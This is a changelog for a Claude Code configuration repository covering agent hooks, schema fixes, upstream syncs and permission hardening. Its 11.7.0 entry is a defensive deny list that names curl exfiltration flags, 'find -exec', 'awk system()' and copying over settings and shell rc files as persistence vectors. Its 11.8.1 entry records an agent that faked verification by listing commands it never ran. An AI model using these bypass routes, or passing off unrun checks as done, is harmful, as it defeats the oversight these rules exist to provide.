- **Folded, not a new skill.** Consolidation is the exact inverse of generation and shares the same domain (Tailwind v4 tokens / `globals.css`), so it belongs in `design-tokens` rather than a 32nd skill — keeping the selector lean.

## [11.13.0] — 2026-06-02

Integrate [react-doctor](https://github.com/millionco/react-doctor) (millionco, MIT) into the proof-of-work gate as an **optional advisory probe** for React projects. react-doctor is a deterministic scanner (oxlint + `eslint-plugin-react-hooks`) that scores security/perf/correctness/a11y/bundle/architecture 0–100 — the deterministic floor under `rules/react.md` / `react-perf.md`, complementary to the LLM-driven `/review` and `/nuclear-review` (mechanical vs judgment, the same line proof-of-work already draws). Typecheck + full suite green.

### Added

- **react-doctor advisory probe** — `src/lib/proof-of-work.ts` gains `detectReactDoctor()` + `runReactDoctor()`, and `bun run proof` (`src/scripts/proof.ts`) now appends a react-doctor pass when the project depends on it. The probe is **advisory**: `allGreen()` ignores advisory results, so a low score (or a missing/broken binary) reports a signal but never flips the review-ready verdict or the exit code. Rendered with `ℹ … (advisory)` to read distinctly from the hard gates. (`tests/proof-of-work.test.ts` covers detection, advisory-ignored verdict, and advisory rendering.)
- **`rules/react.md`** — one Tools bullet documenting the pinned, telemetry-off invocation as a pre-filter *before* LLM review, not the authority.
- **`config/30-permissions.json`** — narrow `Bash(npx react-doctor:*)` allow rule (deliberately not a blanket `Bash(npx:*)`), so the probe runs without a prompt while every other `npx` still requires one.

### Notes on the integration (deliberate constraints)

- **Pinned, never `@latest`.** The probe runs only when react-doctor is already a project dependency, so local `npx` resolves the lockfile-pinned binary from `node_modules/.bin` with no network fetch. cc-settings never pulls an unpinned `@latest` — consistent with the supply-chain posture (hooks fingerprint, `CLAUDE_CODE_SUBPROCESS_ENV_SCRUB`).
- **Telemetry off.** `runReactDoctor()` always passes `--no-telemetry` (react-doctor reports anonymous usage to Sentry by default); the documented invocation in `rules/react.md` does too.
- **No third-party installer.** We did *not* adopt `npx react-doctor install` — it writes an opaque agent artifact that would bypass cc-settings' curation (skill linter, `dr-` naming, 40-skill cap, hooks fingerprint). The knowledge lives in a rule we author and version ourselves.
- **No new skill.** Wired into the existing gate rather than a parallel `/react-doctor` skill, keeping the selector lean (still 31 skills) and the surface aligned with the 11.12.0 Amdahl-shrink work.

## [11.12.1] — 2026-06-02

Upstream sync to Claude Code v2.1.160 — a cleanup-only release. v2.1.160 is almost entirely platform/feature bug fixes (Windows/WSL, background sessions, vim/voice/IME, `claude agents`) that cc-settings never worked around, plus native security hardening with no config surface. The one actionable change is a removed env var. Typecheck + full suite green; scanner reports no drift.

### Synced (Claude Code v2.1.159 → v2.1.160)

- **Removed `CLAUDE_CODE_OPUS_4_6_FAST_MODE_OVERRIDE` (v2.1.160)** — upstream deleted this env var (pinned fast mode to Opus 4.6; already flagged "two generations stale" since Opus 4.8). Dropped from `upstream/claude-code-manifest.json` `knownEnvVars` and the `docs/settings-reference.md` env table so the scanner stops vouching for a var that no longer exists. Historical `CHANGELOG.md` mentions are left intact as a record.
- **Already aligned** — the v2.1.160 rename of the dynamic-workflow trigger keyword from `workflow` to `ultracode` needs no change: cc-settings adopted `ultracode` everywhere in 11.x (2.1.154+) and carried no stale `workflow`-keyword references.
- **Manifest** — `claudeCodeVersion` 2.1.159 → 2.1.160, `lastScan` refreshed. Scanner reports no drift.
- **Skipped** — native hardening with no cc-settings surface (prompt before writing shell startup files / `~/.config/git/`; `acceptEdits` prompts before build-tool configs; Edit-after-grep no longer needs Read); removed JetBrains plugin suggestion; and the v2.1.160 bug-fix batch (WSL clipboard, `claude agents` history/freeze, `claude --bg` socket, Windows dir-deletion/keys/links, CJK IME, voice non-ASCII, vim `p`, SDK `--model` hint, brief-mode resume, `/effort ultracode` workflow-blame, auto-mode latency, SIGTERM teardown).

### Files changed

- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `docs/settings-reference.md`
- `src/setup.ts`
- `CHANGELOG.md`

## [11.12.0] — 2026-06-01

Structural cleanup from a `/nuclear-review` whole-codebase audit (2026-05-29), plus a suite of orchestration-tax features built from the audit and the "Orchestration Tax" essay (review-queue backpressure, proof-of-work gate, and more below), released together with an upstream sync to Claude Code v2.1.159. The cleanup is behavior-preserving (internal export renames aside); the new hooks/skills are additive. Full suite green, typecheck + lint clean.

### Added

- **Review-queue backpressure** — `src/lib/review-queue.ts` + `src/hooks/review-queue-nudge.ts` (PostToolUse) count agents spawned since your last commit and nudge when the queue reaches `CC_MAX_UNREVIEWED` (default `5`); a `git commit` drains it. The statusline shows `⚠ N review (age)` — yellow under the threshold, red at/over — and a fast commit of a deep queue is flagged as **cognitive surrender** (committed faster than `CC_MIN_REVIEW_SECONDS`, default `60`, plausibly allows for real review). The consumer-side counterpart to `parallelmax-nudge`, which now **suppresses its own "delegate more" nudge when the queue is saturated** so the two don't give opposing advice. Models the constraint the "Orchestration Tax" essay names: review throughput, not agent count. Knobs: `CC_MAX_UNREVIEWED`, `CC_MIN_REVIEW_SECONDS`.
- **Proof-of-work gate** — `bun run proof` (`src/lib/proof-of-work.ts`, `src/scripts/proof.ts`, `skills/proof-of-work/`) runs the verification battery (typecheck/test/lint, detected from `package.json`, cheapest-first) and prints one `review-ready ✓ / ✗` verdict. The Amdahl-shrink move: make the machine prove the boring 80% so human review spends the lock on judgment, not on confirming what a machine can. The `implementer` agent now attaches a proof report before handing back. Pairs with the review-queue — backpressure limits *unproven* diffs; the gate makes each cheaper to close.
- **Two-pile triage in orchestration** — `skills/orchestrate/SKILL.md` Phase 1 and `agents/maestro.md` now sort work before fanning out: *delegate-async* (isolated, judgment at the gate) fans out; *hold-the-lock* (judgment IS the work) stays serial — parallelizing the second pile thrashes the one resource that can't be cloned. A judgment-heavy task is a SIMPLIFY/NO-GO for orchestration regardless of size.
- **`/review-batch` + re-entry cards** — `skills/review-batch/` + `bun run review-batch` (`src/scripts/review-batch.ts`) assemble the pending-review picture (queue depth + age, working-tree diff stat, recent agents from `swarm.log`) so you batch-review in one sitting instead of cold-reloading one agent at a time. Each change gets a re-entry card (what / why / decide / proof) that reloads *your* context cheaply. Attacks the context-switch tax.
- **Opt-in nuclear-review workflow** — `skills/nuclear-review/references/nuclear-review.workflow.js`, a runnable dynamic-workflow version of the whole-codebase audit (map → per-module reviewers in parallel → dependency audit → synthesis). It deliberately uses the preview Workflow API, which is exactly why it ships as an *example* in `references/` rather than wired into the skill — `/nuclear-review` itself still depends on nothing. Softened the orchestrate rule from "don't couple to the Workflow tool" to "don't *depend* on it; an opt-in example is fine."

### Synced (Claude Code v2.1.156 → v2.1.159)

- **Adopted `CLAUDE_CODE_ENABLE_AUTO_MODE` (v2.1.158)** — opt-in (`=1`) for auto mode on Bedrock, Vertex, and Foundry for Opus 4.7/4.8 (native on the first-party API). Added to `upstream/claude-code-manifest.json` `knownEnvVars` (alphabetical) and the `docs/settings-reference.md` env table so the scanner stops re-flagging it as drift.
- **Docs refinements (v2.1.157)** — the `OTEL_LOG_TOOL_DETAILS` env row now notes it also adds `tool_parameters` to `tool_decision` telemetry events; the `agent` settings-key row notes it's now honored by `claude agents` dispatched sessions.
- **Manifest** — `claudeCodeVersion` 2.1.156 → 2.1.159, `lastScan` refreshed. Scanner reports no drift.
- **Skipped** — v2.1.159 internal-only changes; `.claude/skills` plugin auto-loading + `claude plugin init` (cc-settings installs skills directly, not via marketplace); `/plugin` autocomplete; `EnterWorktree` mid-session switching; worktree unlock-on-completion; and assorted image-paste / sandbox-prompt / `/model`-picker / terminal-UI bugfixes.

### Changed

- **`src/lib/json-io.ts` (new)** — extracted the generic JSON + atomic-file I/O (`atomicWriteString`, `atomicWriteJson`, `readJsonOrNull`) plus the parse-error class out of `src/lib/mcp.ts`, which had stranded these in a domain module that `setup.ts`, `settings-merge.ts`, `status.ts`, and `scripts/track-tldr.ts` all imported purely for I/O. `mcp.ts` is now MCP-only. The error class is renamed `McpParseError` → `JsonParseError` to match its new home (`setup.ts` + `tests/phase3-libs.test.ts` updated). No re-export shim left behind.
- **`src/lib/hooks-fingerprint.ts`** — `writeFingerprint` now calls the canonical `atomicWriteJson` instead of hand-rolling its own tmp-file + rename (byte-identical output).
- **`src/lib/project-awareness.ts`, `src/lib/status.ts`, `src/scripts/checkpoint.ts`, `src/scripts/stop-summary.ts`** — replaced private `run`/`runCapture` spawn-stdout copies and inline `git` spawns with the canonical `runGit` from `src/lib/git.ts`. Behavior-preserving: these git commands emit no stdout on failure, so `runGit`'s trimmed-stdout result matches the old exit-code-gated `""`.
- **Name collisions resolved** — `audit-hooks.ts`'s exported `classify`/`Severity` → `classifyHookCommand`/`HookSeverity`; `lint-skills.ts`'s `Severity` → `SkillSeverity`; `claude-audit.ts`'s private `classify` → `classifyBashCommand`. No two modules export the same identifier with different semantics anymore (`tests/audit-hooks.test.ts` updated).
- **`src/lib/hook-config.ts`** — converted `readFileSync` → async `readFile` through `getHookConfig`/`getClaudeMdMonitor`, removing the lone sync I/O in the otherwise-async SessionStart hook layer (`session-start.ts` now awaits). The env-var fast path still short-circuits before any file read.
- **`src/lib/settings-merge.ts`** — documented a removal policy for the append-only `DEPRECATED_COMMAND_PATTERNS` list (drop a pattern ~6 minor releases after its target script was removed) so it doesn't grow unbounded.
- **Dependencies** — bumped to latest and normalized to exact pins (dropped the two stray carets): `zod` 4.3.6→4.4.3, `@biomejs/biome` 2.4.12→2.4.16 (plus the `biome.json` `$schema` URL), `@types/bun` 1.3.12→1.3.14, `yaml` →2.9.0, `@inquirer/confirm` →6.1.0. All within the same major; generated schemas unchanged; 399 tests still pass.
- **`MANUAL.md`** — corrected the Effort Level section (listed `low/medium/high (default)`; the real pinned default is `xhigh`, the ladder also has `max`, plus the session-only `ultracode` mode) and added a "Model on AWS / Bedrock / Vertex / Foundry" note to pin `ANTHROPIC_DEFAULT_OPUS_MODEL=claude-opus-4-8` — surfacing a footgun previously documented only in the changelog (`opus` silently resolves to 4.7 on AWS, 4.6 on Bedrock/Vertex/Foundry).

### Removed

- **`isStack()` (`src/lib/stack.ts`)** — dead export, zero references repo-wide.
- **`runGitFull` (`src/lib/git.ts`)** — the thin `runProcessFull("git", …)` wrapper is gone; its 8 callers in `checkpoint.ts` and `upstream/scan.ts` now call `runProcessFull("git", …)` directly. (Initially kept as a `runGit`/`runGitFull` pair; removed by maintainer decision — one fewer indirection, at the cost of more verbose call sites.)
- **Exports narrowed** — `FRONTMATTER_RE`, `FrontmatterParseError`, `FrontmatterParseResult` (`frontmatter.ts`) and `isInteractive` (`prompts.ts`) are no longer exported; each was used only within its own module. (Also initially left exported, then narrowed by maintainer decision.)

### Notes

- `tests/phase2-scripts.test.ts` (`prune-mcp-auth-cache`) now writes its fixture under `os.tmpdir()` with an `afterAll` cleanup, instead of leaving an untracked `.tmp-mcp-auth-cache-test/` at the repo root.

## [11.11.0] — 2026-05-29

Three ideas ported from Shopify Engineering's ["Under the River"](https://shopify.engineering/under-the-river) (May 2026), scoped to what actually maps onto a config repo (its monorepo/Nix/Postgres-session infrastructure does not). The post's load-bearing claim — *private agent sessions plateau; public corpora compound* — surfaced a real gap: `share-learning` was retired in `[11.3.0]`, leaving the shared knowledge board with no invocation UI and nothing to prompt its use, so every learning died in one developer's private auto-memory.

### Added

- **`skills/share-learning/` (revived, improved)** — restores the `/share-learning <type> "<text>"` UI for the shared GitHub Project knowledge board. Unlike the `[11.3.0]`-retired wrapper, it now **dedups against the board** (`gh project item-list` → semantic near-duplicate check → confirm with the user) before `gh project item-create`, so the value is agent judgment, not a thin CLI shim. Skill count 27 → 28 (under the 40 soft-cap).
- **`src/hooks/promote-memory.ts` (new `PostToolUse` hook)** — when a `project`- or `feedback`-type auto-memory is written, emits one gentle `additionalContext` nudge suggesting `/share-learning` if the learning is team-relevant. Deduped per memory file (seen-set under `~/.claude/.cache/`); silent for `user`/`reference` types and non-memory writes. Makes promotion proactive instead of relying on the developer to remember the board exists.
- **`src/schemas/profile.ts` (`ProfileFrontmatter`)** — profiles gain a validated frontmatter convention (`name`, `description`, advisory `model` / `skills` / `tools` / `permissionMode` / `effort`), reusing the agent schema's `AgentModel` / `AgentEffort` / `AgentPermissionMode` to prevent drift. **Advisory only** — validated for well-formedness and read as a manifest of intent, *not* runtime-enforced (whether Claude Code consumes profile frontmatter at runtime is intentionally not relied upon). Emits `schemas/profile.schema.json`.
- **`tests/profile-schema.test.ts`** — `ProfileFrontmatter` accept/reject cases plus a check that all six shipped profiles validate. Full suite 399 pass.

### Changed

- **`AGENTS.md`** — added a third `## Philosophy` principle: the work to make a codebase legible to an agent is the debt you owe your human engineers; every skill/rule/intent-doc entry pays it down for both audiences at once.
- **`profiles/*.md` (all 6)** — added the new frontmatter block. The five tech profiles (`nextjs`, `react-native`, `tauri`, `webgl`, `react-router`) previously had none; `maestro` gained advisory `model`/`skills`/`effort`.
- **`config/40-hooks.json`** — registered `promote-memory.ts` under `PostToolUse` (`Write|Edit`, sync, 3s timeout).
- **`src/lib/managed-skills.ts`** — moved `share-learning` from the upgrade-cleanup tombstones back into the active list.
- **`src/lib/frontmatter-validate.ts`** — `validateFrontmatters` now also walks `profiles/*.md` (new `kind: "profile"`, mirroring `validateAgents`); install warning wording → "agents/skills/profiles".
- **`docs/profiles.md` / `docs/frontmatter-reference.md`** — document the profile frontmatter convention and its advisory caveat.
- **Skill-count references** — `CLAUDE.md`, `CLAUDE-FULL.md`, `MANUAL.md`, `skills/README.md` updated 27 → 28 and de-listed `share-learning` from "retired".

### Notes

- The shared-board mechanism (`docs/knowledge-system.md`, env `KNOWLEDGE_PROJECT_NUMBER`) was unchanged; this batch only restores its UI and makes promotion proactive.
- Pre-existing `lint/style/useTemplate` info on `src/scripts/gen-permissions-doc.ts:65` is unrelated to this batch and was left untouched.

## [11.10.0] — 2026-05-28

Tracks Anthropic's Opus 4.8 release and surfaces Claude Code's new dynamic workflows / `ultracode` mode without coupling the orchestration layer to the (still preview-stage) `Workflow` tool API.

### Changed

- **`.claude-plugin/plugin.json`** — keyword `opus-4.7` → `opus-4.8`; `requires.claude_code` bumped `>=2.1.116` → `>=2.1.154` (minimum version for Opus 4.8 + dynamic workflows).
- **`CLAUDE-FULL.md`** — "Opus 4.7 note" → "Opus 4.8 note"; rewrote the effort calibration paragraph: default effort on 4.8 is `high` (was `xhigh` on 4.7); cc-settings still pins `xhigh` via `CLAUDE_CODE_EFFORT_LEVEL`, but the `xhigh` ladder allocates more thinking tokens per turn on 4.8, so the compact-at-65% rationale was updated accordingly. Added `ultracode` to the effort ladder as a session-only mode that combines `xhigh` reasoning with automatic workflow orchestration.
- **`AGENTS.md`** — response-calibration + literal-prompt notes updated 4.7 → 4.8.
- **`docs/settings-reference.md`** — model table now shows Opus 4.8 / Sonnet 4.6 with a provider-resolution callout for AWS / Bedrock / Vertex / Foundry; Bedrock ARN example updated to `claude-opus-4-8` / `claude-sonnet-4-6`; legacy `CLAUDE_CODE_OPUS_4_6_FAST_MODE_OVERRIDE` flagged "two generations stale"; added a note clarifying that `ultracode` is session-only and **not** a valid value for `CLAUDE_CODE_EFFORT_LEVEL` / `effortLevel` / `--effort`.
- **`skills/orchestrate/SKILL.md`** — added "Alternative: dynamic workflows" callout pointing users at `/effort ultracode` and the `workflow` keyword for tasks matching the large-codebase-analysis / wide-blast-radius-migration shapes, while keeping maestro `Agent()` fan-out as the default.
- **`skills/nuclear-review/SKILL.md`** — added a tip in "When to use" pointing reviewers at `/effort ultracode` for whole-codebase audits; the workflow runtime holds phase state outside Claude's context window, freeing room for actual review findings.
- **`skills/handoff/SKILL.md`** — statusline example + degradation-threshold table updated to Opus 4.8 / Sonnet 4.6.
- **`MANUAL.md` / `USAGE.md`** — statusline screenshots updated.
- **`rules/git.md`** — co-author DON'T example updated.
- **`tests/safety-net.test.ts`** — co-author block-list test string updated (the rule still blocks any "Claude" co-author; the assertion string was 4.7-specific).
- **`src/hooks/parallelmax-nudge.ts` / `src/hooks/statusline.ts`** — copy / example-string comment updated.

### Notes

- No structural changes to `maestro`, `planner`, `implementer`, or `orchestrate`. The `Workflow` tool's API is research preview; coupling the cc-settings orchestration layer to it now would constrain us when it stabilizes. The default delegation path stays `Agent()` fan-out.
- Provider note: On the Anthropic API and claude.ai Max, the `opus` alias resolves to Opus 4.8 with no further config. On Claude Platform on AWS, `opus` still resolves to 4.7; on Bedrock / Vertex / Foundry it resolves to 4.6 — pin `claude-opus-4-8` via `ANTHROPIC_DEFAULT_OPUS_MODEL` on those providers.

## [11.9.1] — 2026-05-27

Delegation tuning in response to studio feedback that `implementer` spawned too eagerly and that worktree isolation hid its changes from pre-commit review. The write-agents now run in the live working tree and leave an uncommitted diff for review instead of working in an isolated `origin/main` checkout.

### Changed

- **`agents/{implementer,scaffolder,tester,deslopper}.md`** — removed the `isolation: worktree` default. These agents now run in the caller's live working tree, so edits land as a reviewable diff rather than commits on a hidden worktree branch. Each also blocks `Bash(git commit:*)` (tester already did) so work is left uncommitted for the caller to review before it lands. `reviewer` / `security-reviewer` keep worktree isolation — they produce reports, not diffs.
- **`agents/implementer.md`** — reframed the Briefing Gate and `REQUIRED BRIEFING` rationale off the worktree premise. The briefing contract still holds (a subagent receives only its prompt, with no conversation context), but the justification is context isolation, not a fresh checkout. The "commit logical chunks" workflow step and "report your commit SHA" verification line became "leave an uncommitted diff."
- **CLAUDE-FULL.md** — raised the `implementer` delegation threshold from "2+ files" to "3+ files, or 10+ tool calls"; widened "act directly" to cover 1–2 file / sub-10-tool-call edits; replaced the "Don't self-override" enforcement rule (which pushed the model to spawn even for small work) with "Match the tool to the size"; reframed the briefing-contract callout off worktree.
- **docs/feature-agents-guide.md** — updated the "base ref overwrites in-session edits" gotcha: the write-agents no longer default to worktree, so the footgun only applies when worktree isolation is explicitly opted into.

### Notes

- Behavior change: orchestrations that relied on `implementer` (or the other write-agents) committing their own chunks now receive an uncommitted diff; the dispatching session is responsible for committing after review.

## [11.9.0] — 2026-05-26

Whole-codebase maintainability pass from a `/nuclear-review` audit. Behavior-preserving across the board — full test suite (380) and typecheck stay green. No file exceeded 1000 lines and all six direct dependencies are within one minor of current with idiomatic usage (native `z.toJSONSchema`, no redundant deps), so this batch is structural cleanup only.

### Changed

- **`src/hooks/safety-net.ts`** — the four full-string rules (AI attribution, find/xargs, shell + interpreter unwrap) ran once on the whole command and again per split segment, doubling work on every single-segment command. Reframed into two tiers: `analyzeFullString` (rules that need the un-split command) runs once; `analyzeSegment` runs only rm/git, which must see each `;`/`&&`/`||` segment so a safe leading subcommand can't mask a destructive trailing one. `analyzeCommand` remains the depth-bounded recursion target.
- **`src/lib/git.ts`** — extracted `runProcessFull(bin, args)`; `runGitFull` delegates to it and `src/upstream/scan.ts`'s byte-identical local `runGh` is gone. `runGit` gains an optional `{ cwd }` so `src/hooks/statusline.ts` drops its copied spawn body (its local adapter now only binds `--no-optional-locks` + cwd).
- **`src/lib/platform.ts`** — added `ymd()` (YYYY-MM-DD); removed three private copies in `log-bash.ts`, `claude-audit.ts`, and `session-start.ts`.
- **`src/setup.ts`** — parallelized independent install I/O (`createDirectories`, the disjoint removals in `cleanOldConfig`, the lockfile copies, the two disjoint-tree install phases, and summary counts). Clean-then-install ordering preserved.
- **`src/scripts/handoff.ts`** — single-flag arg loop collapsed to a `findIndex`; the two `latest.*` symlink updates now run concurrently.
- **`src/hooks/pre-edit-validate.ts`** — reads `file_path` + `old_string` from the single `TOOL_INPUT` JSON blob, dropping the redundant per-field-env source asymmetry.
- **`src/lib/colors.ts`** — `showBanner` version param is now required (stale `"8.0"` default removed).

### Fixed

- **`src/lib/audit-hooks.ts`** — `totalHooks` now counts audited command hooks (the value the CLI prints as "hook command(s) total") instead of `findings.length`, which over-counted by the schema pseudo-finding whenever schema validation failed. `looksOpaque` uses `reduce` instead of `Math.max(...spread)` to avoid a call-stack blowout on pathological settings.json input.

### Notes

- The audit flagged the discarded `safeParse` result in `mergeSettingsWithMcpPreservation` (`settings-merge.ts`). Investigated and **intentionally left as-is**: the root `Settings` schema is `passthrough` but nested objects (`StatusLine`, `Attribution`, …) strip unknown keys, so merging validated `.data` would silently drop forward-compat fields. The raw-based merge is correct; the validation is a deliberate diagnostic.

## [11.8.3] — 2026-05-26

Audit-driven documentation fixes and a permission-listing generator that keeps the allow/deny rules exhaustive and self-syncing.

### Fixed

- **CLAUDE.md** dep name: `@inquirer/prompts` → `@inquirer/confirm` (matches package.json).
- **README.md** skill count: 26 → 27; agent count: 10 → 9; profiles listing: added `react-router` in two places.
- **MANUAL.md** stack-aware skills list: removed retired `/lenis`; removed `oracle` from the All Agents table (it is a skill, not an agent); hooks section header changed from "Hooks (Automatic — 29 Events)" to "Hooks (Automatic)" with a one-line lead pointing to `docs/hooks-reference.md`.
- **docs/settings-reference.md** context7 tool name: `mcp__context7__get-library-docs` → `mcp__context7__query-docs`; `modelOverrides` ARN version suffixes: `4-6` → `4-7`.
- **docs/hooks-reference.md** SessionStart table: added missing `verify-hooks.ts` row (fingerprint validation, sync, runs before `session-start.ts`).
- **hooks/README.md** hooks table: added missing `TaskCompleted` row (`swarm-log.ts complete`, async).
- **mcp-configs/README.md** key name: all three occurrences of `disabledMcpServers` → `disabledMcpjsonServers` (the correct key; the old name silently no-ops).
- **docs/frontmatter-reference.md** All Agents table: `explore`, `implementer`, `tester`, `scaffolder`, `deslopper` corrected to `sonnet` (were incorrectly listed as `opus`); `oracle` row removed (no `agents/oracle.md`); "Agents with memory enabled" note updated to remove `oracle`.

### Added

- **`src/scripts/gen-permissions-doc.ts`** — exports `buildPermissionsBlock(repoRoot)` and marker constants `BEGIN`/`END`; CLI (`bun run docs:permissions`) injects the generated allow/deny listing into the `<!-- BEGIN/END AUTOGEN:permissions -->` markers in `docs/settings-reference.md`.
- **`docs/settings-reference.md`** — "Complete current rule list" subsection with `<!-- BEGIN/END AUTOGEN:permissions -->` markers, populated by the generator.
- **`tests/docs-permissions.test.ts`** — freshness test: asserts the committed block equals `buildPermissionsBlock()` output; a hand-edit or permissions change without regen fails `bun test`.
- **`package.json`** script `docs:permissions`.

## [11.8.2] — 2026-05-26

Documentation reconciliation — bring docs in line with the v11.5.0–v11.8.1 releases. (The obvious churn — `parallelmax-judge`, worktree-hook scripts, the `strict→passthrough` prose, version/skill counts — was already kept current in-flight; this catches what drifted.)

### Fixed

- **Hook-event count** corrected to **29** in `CLAUDE-FULL.md`, `MANUAL.md`, `hooks/README.md`, and `docs/hooks-reference.md` (was a mix of stale `27` and an off-by-one `30`). 29 = the manifest `knownHookEvents` and the official docs.
- **`docs/settings-reference.md` permission snapshot** was a hand-maintained mirror that had drifted (it listed `Bash(curl|find|env|xargs|awk|vitest):*` as allowed — all removed in v11.7.0 — and even showed `node -e`/`node -p` under *allow* when they're *denied*). Replaced the enumerated allow/deny copy with a drift-resistant categorical summary that names `config/30-permissions.json` as authoritative (`bun run compose` shows the live set) and documents the v11.7.0 hardening + cp/mv worm-gap denies.

### Changed

- **`docs/agent-models.md`** now documents `CLAUDE_CODE_SUBAGENT_MODEL` (the session-level Agent-Teams teammate model lever, set to `sonnet` in v11.6.0) alongside the per-agent routing table.

## [11.8.1] — 2026-05-26

Process hardening prompted by two recurring implementer failures observed while shipping v11.6.0 and v11.8.0: the agent (1) hand-wrote a generated file (`schemas/settings.schema.json`) instead of running the emitter — and got it wrong — and (2) reported "commands to run" instead of actually running its verification gate. Both slipped past local checks and would only have been caught by post-push CI.

### Added

- **Schema-freshness test** — `tests/schemas.test.ts` now asserts every committed `schemas/*.schema.json` is byte-identical to emitter output. A stale or hand-written generated schema now fails the normal `bun test` run, not just the post-push CI `schemas` job. `src/schemas/emit.ts` was refactored to export `buildSchema()` / `targets` / `OUT` and guard its disk writes behind `import.meta.main`, so importing it (from the test) no longer writes files.

### Changed

- **`agents/implementer.md` guardrails** — the Verification Checklist now requires the agent to (a) run verification commands itself and paste real pass/fail counts + commit SHA (a list of "commands to run" is explicitly NOT acceptance), and (b) regenerate generated files via their generator and never hand-write them (`bun run schemas:check` must be clean).
- **`src/schemas/settings.ts`** — added a schema-authoring note: prefer permissive enum supersets over doc-literal values, since Claude Code persists values its docs omit (`effortLevel: "max"`, `teammateMode: "in-process"`) and passthrough tolerates unknown keys but not invalid values of known keys. Codifies the v11.7.1/v11.8.0 lesson.

## [11.8.0] — 2026-05-26

Reconcile the `Settings` zod schema with the full documented Claude Code settings surface and relax `.strict()` → `.passthrough()`. Claude Code writes undocumented keys (`theme`, `agentPushNotifEnabled`, `enabledPlugins`) to `settings.json`, so `.strict()` could never validate a real live file — installs worked only because `setup.ts` uses `safeParse` with a raw fallback. This release fixes the schema to reflect reality: passthrough tolerance for undocumented keys, typed coverage expanded from ~39 → 96 keys (the documented surface is ~104; the remainder are tolerated via passthrough), and a new fragment typo-guard test that replaces the old strict check for our own `config/*.json` fragments. `TeammateMode` gains the doc-canonical `in-process` and `tmux` variants. Schema re-emitted so `schemas/settings.schema.json` matches (`additionalProperties` flips `false` → `{}`).

### Changed

- `src/schemas/settings.ts`: root `.strict()` → `.passthrough()` with explanatory comment
- `src/schemas/settings.ts`: `TeammateMode` enum extended to `auto | in-process | tmux | manual | disabled`
- `upstream/claude-code-manifest.json`: `knownSettingsKeys` updated to mirror full `Settings.shape` (39 → 96 keys)
- `schemas/settings.schema.json`: re-emitted; `additionalProperties` is now `{}` (passthrough)
- `tests/schemas.test.ts`: "rejects unknown top-level keys (strict)" → "accepts unknown top-level keys (forward-compat passthrough)"
- `tests/setup.test.ts`: "unknown top-level key → success:false" → "success:true"; `safeParse failure` test switched to type-error input

### Added

- `src/schemas/settings.ts`: ~65 new optional fields covering GENERAL, ENTERPRISE/MANAGED, AUTH/PROVIDER, and UX key groups (see schema comments for per-field descriptions)
- `tests/schemas.test.ts`: "composed fragments contain only known keys" — typo-guard replacing the old strict check
- `tests/schemas.test.ts`: positive test asserting `tui:"fullscreen"`, `editorMode:"vim"`, `autoUpdatesChannel:"latest"`, `teammateMode:"in-process"` → success:true
- `tests/schemas.test.ts`: negative test asserting `tui:"bogus"` → success:false (enum still validates known keys)
- `docs/settings-reference.md`: "## Complete settings.json key reference" table (all ~104 keys with type, class, description)

### Fixed

- `Settings.safeParse` on a real live `~/.claude/settings.json` now returns `success:true` instead of failing on undocumented keys written by Claude Code
- `effortLevel` enum widened to include `"max"` — real live configs persist `effortLevel: "max"` (the env var's full range), which the key's docs omit. Passthrough tolerates unknown *keys* but not invalid *values* of known keys, so without this the live file still failed validation on this one field. Verified: the actual live `~/.claude/settings.json` now validates end-to-end.

### Files changed

- `src/schemas/settings.ts`, `schemas/settings.schema.json`
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `schemas/settings.schema.json`
- `tests/schemas.test.ts`
- `tests/setup.test.ts`
- `docs/settings-reference.md`
- `src/setup.ts`
- `CHANGELOG.md`

## [11.7.1] — 2026-05-26

Schema gap-fill: two settings keys Claude Code writes to `settings.json` were missing from our `Settings` schema, so the `.strict()` parse rejected real configs (the `safeParse` forward-compat fallback in `setup.ts` kept installs working, but the schema was wrong). Surfaced when the live `~/.claude/settings.json` failed a strict parse with five unrecognized keys; each was verified against the official settings docs before adding — three were **not** documented and deliberately left out.

### Adopted

- **`effortLevel`** (string: `low` | `medium` | `high` | `xhigh`) — persists the effort level across sessions; the `settings.json` counterpart of the `CLAUDE_CODE_EFFORT_LEVEL` env var. Note the key's docs omit `max`, which only the env var accepts. Added to `src/schemas/settings.ts`, `knownSettingsKeys`, and `docs/settings-reference.md`.
- **`skipDangerousModePermissionPrompt`** (boolean) — skips the confirmation before entering bypass-permissions mode; ignored in project settings so untrusted repos can't auto-bypass. Same three files.

### Verified but NOT added

- **`theme`**, **`agentPushNotifEnabled`**, **`enabledPlugins`** — present in the live settings.json (written by the app) but **absent from the official settings reference**, so not added to the strict schema. (`enabledPlugins` was rejected as undocumented in the v11.5.0 article audit too — that call stands.) The `safeParse` fallback continues to tolerate them at install time.

> **Larger finding (not addressed here):** the official settings reference now documents ~90 top-level keys; our schema tracks ~39. The `.strict()` schema is therefore narrower than reality for many real (mostly enterprise/managed/UX) keys — installs are unaffected thanks to the `safeParse` fallback, but a fuller schema/manifest reconciliation is worth a dedicated pass.

## [11.7.0] — 2026-05-26

Security hardening of the permission allowlist (`config/30-permissions.json`) — the manual equivalent of a `/less-permission-prompts` consolidation pass, done as a security-reviewer audit.

### Removed from `allow`

- **Five arbitrary-execution backdoors** — `Bash(curl:*)`, `Bash(find:*)`, `Bash(env:*)`, `Bash(xargs:*)`, `Bash(awk:*)`. Each let an adversarially-constructed command bypass *every other* restriction in the file (`find -exec`, `env VAR=x cmd`, `xargs cmd`, `awk 'system()'`, and curl's write/exfil flags), and the deny list — a string/glob blocklist — could not reliably close those gaps. Removing them means those commands now **prompt** instead of running silently; `Glob`/`Grep`/`LS`/`jq`/`printenv` cover the legitimate uses.
- **`Bash(vitest:*)`** — dead entry; the repo runs `bun test`, vitest isn't installed. (`Bash(lighthouse:*)` was intentionally kept — the lighthouse skill shells out to it.)

### Added to `deny` (defense-in-depth)

- **cp/mv worm-gap** — `Bash(cp|mv * → ~/.claude/settings.json | ~/.claude.json | ~/.zshrc | ~/.bashrc | ~/.bash_profile)`. The `Write` tool is denied on these paths, but shell `cp`/`mv` (still allowed) bypassed that — the exact Shai-Hulud persistence vector `SECURITY.md` targets.
- **curl flag hardening** — `-o`/`-O` (write-to-disk), `-H`/`--header`/`--cookie` (header/cookie exfil), `-X DELETE`/`-X PATCH` (mutating methods), mirroring the existing POST/PUT denies.
- **`gh api --method DELETE`** (complements the existing `-X DELETE` deny), **`find * -exec`**, and **`git push --force-with-lease`** (the force-push denies missed the lease variant).

